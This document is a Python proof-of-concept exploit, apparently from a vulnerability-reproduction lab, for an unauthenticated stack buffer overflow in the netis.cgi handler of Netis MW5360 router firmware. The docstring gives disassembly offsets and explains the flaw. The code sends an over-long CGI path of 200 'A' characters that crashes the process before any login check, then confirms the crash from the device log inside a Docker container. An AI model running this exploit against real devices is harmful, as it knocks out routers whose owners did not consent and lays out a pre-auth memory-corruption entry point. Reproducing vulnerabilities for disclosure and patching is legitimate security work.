#!/usr/bin/env python3
"""VULN-mw5360-21-stkof-argv0-main — Netis Systems MW5360 V1.0.1.7563
unauthenticated stack buffer overflow in netis.cgi main() via the CGI-name
path component (argv[0]) (CWE-121).

Vendor boa maps every /cgi-bin/*.cgi request to /bin/netis.cgi and builds
argv[0] as "./" + basename(request_path).  netis.cgi dispatches on the
basename of argv[0] (IGD_CGI_FUN_MAP / IGD_GetCgiHandler), but before any
login check main() (0x407218) walks argv[0] by '/' and copies each path
component into a 0x40-byte stack buffer at $fp+0x148 with an unbounded
strncpy:

    0x40733c  memset(buf, 0, 0x40)                       ; $fp+0x148, 64 bytes
    0x407374  index_next_char(argv[0], '/', &idx)        ; idx at $fp+0x188
    0x4073a8  strncpy(buf, argv[0]+start, idx-start)     ; no bound check
    0x4073b0  idx = *(int *)($fp+0x188) + 1              ; the overflow has
                                                         ; just overwritten idx

For argv[0] = "./<name>.cgi" the last component is len(name)+4 bytes.  A
component of 67+ bytes overwrites the 64-byte buffer and the adjacent int
`idx` at $fp+0x188 with the URL characters (0x41...), so the next loop
iteration indexes argv[0] with that corrupted value and the process dies.
The binary's own SIGSEGV handler then prints

    ./<name>.cgi(segv_handler+0x40)[0x4071d0]

into /var/log/boa.log.  The request is made without any Cookie/session and
the overflow happens before check_login() (0x40759c), i.e. it is pre-auth.

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line;
  2. unauthenticated context: skk_get.cgi routerState reports login_flag=0
     (no Cookie was ever sent);
  3. control: a short unknown CGI name (/cgi-bin/zzz.cgi) -> HTTP 200 and no
     new segv_handler line;
  4. control: a 54-byte component (50 'A' + ".cgi", below the 64-byte buffer)
     -> HTTP 200 and no new segv_handler line;
  5. trigger: a 204-byte component (200 'A' + ".cgi") -> HTTP 200 empty body
     and boa.log gains one segv_handler line that names the long CGI path;
  6. service alive: GET /login.html still returns 200 (only the CGI child
     died; boa itself keeps serving).

Observation of /var/log/boa.log uses `docker exec` on the lab container found
through the published port; that is a lab-only observation helper.

Usage:
    python3 poc/vuln-mw5360-21-stkof-argv0-main.py --target http://127.0.0.1:56241
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-21-stkof-argv0-main.py --target 127.0.0.1 --port 56241
"""
import argparse
import json
import os
import re
import subprocess
import sys
import time
import traceback
import urllib.error
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
GOOD_PATH = "/login.html"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    """Run a shell command inside the container (lab observation helper)."""
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, errors="replace", timeout=15)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def segv_lines(container):
    """Lines netis.cgi's own SIGSEGV handler wrote to /var/log/boa.log."""
    rc, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return [l.strip() for l in out.splitlines() if "segv_handler" in l]


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline: no previous segv_handler line --------------------------
    before = segv_lines(container)
    checks.add("baseline: no segv_handler line in boa.log", len(before) == 0,
               f"segv_count={len(before)}")

    # --- 2. unauthenticated context ------------------------------------------
    st0, body0 = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body0)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: routerState reports login_flag=0",
               st0 == 200 and lf == "0", f"HTTP {st0} login_flag={lf}")

    # --- 3. control: short unknown CGI name ---------------------------------
    st1, body1 = http_request(f"{base}/cgi-bin/zzz.cgi")
    time.sleep(0.3)
    l1 = segv_lines(container)
    checks.add("control: /cgi-bin/zzz.cgi -> HTTP 200, no crash",
               st1 == 200 and len(l1) == len(before),
               f"HTTP {st1} len={len(body1)} segv_count={len(l1)}")

    # --- 4. control: below-threshold component ------------------------------
    small = "A" * 50
    st2, body2 = http_request(f"{base}/cgi-bin/{small}.cgi")
    time.sleep(0.3)
    l2 = segv_lines(container)
    checks.add("control: 54-byte component (50A+.cgi, fits 64-byte buffer) -> no crash",
               st2 == 200 and len(l2) == len(before),
               f"HTTP {st2} len={len(body2)} segv_count={len(l2)}")

    # --- 5. trigger: 204-byte component -------------------------------------
    big = "A" * 200
    st3, body3 = http_request(f"{base}/cgi-bin/{big}.cgi")
    time.sleep(0.5)
    after = segv_lines(container)
    new = after[len(before):]
    checks.add("trigger: 204-byte argv[0] component answers HTTP 200",
               st3 == 200, f"HTTP {st3} len={len(body3)}")
    checks.add("trigger: boa.log gained a segv_handler line naming the long CGI path",
               len(new) == 1 and big in new[0], f"new={new[:1]}")

    # --- 6. service alive ----------------------------------------------------
    st4, _ = http_request(f"{base}{GOOD_PATH}")
    checks.add("service alive after crash: GET /login.html -> 200", st4 == 200,
               f"HTTP {st4}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = (f"unauthenticated GET /cgi-bin/{big[:12]}...{big[-4:]}.cgi (204-byte argv[0] component) -> "
          f"HTTP {st3} and boa.log gained {new[0][:80] if new else 'none'}; "
          f"54-byte and short-name controls added no segv line; login_flag={lf}; "
          f"/login.html after crash HTTP {st4}")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
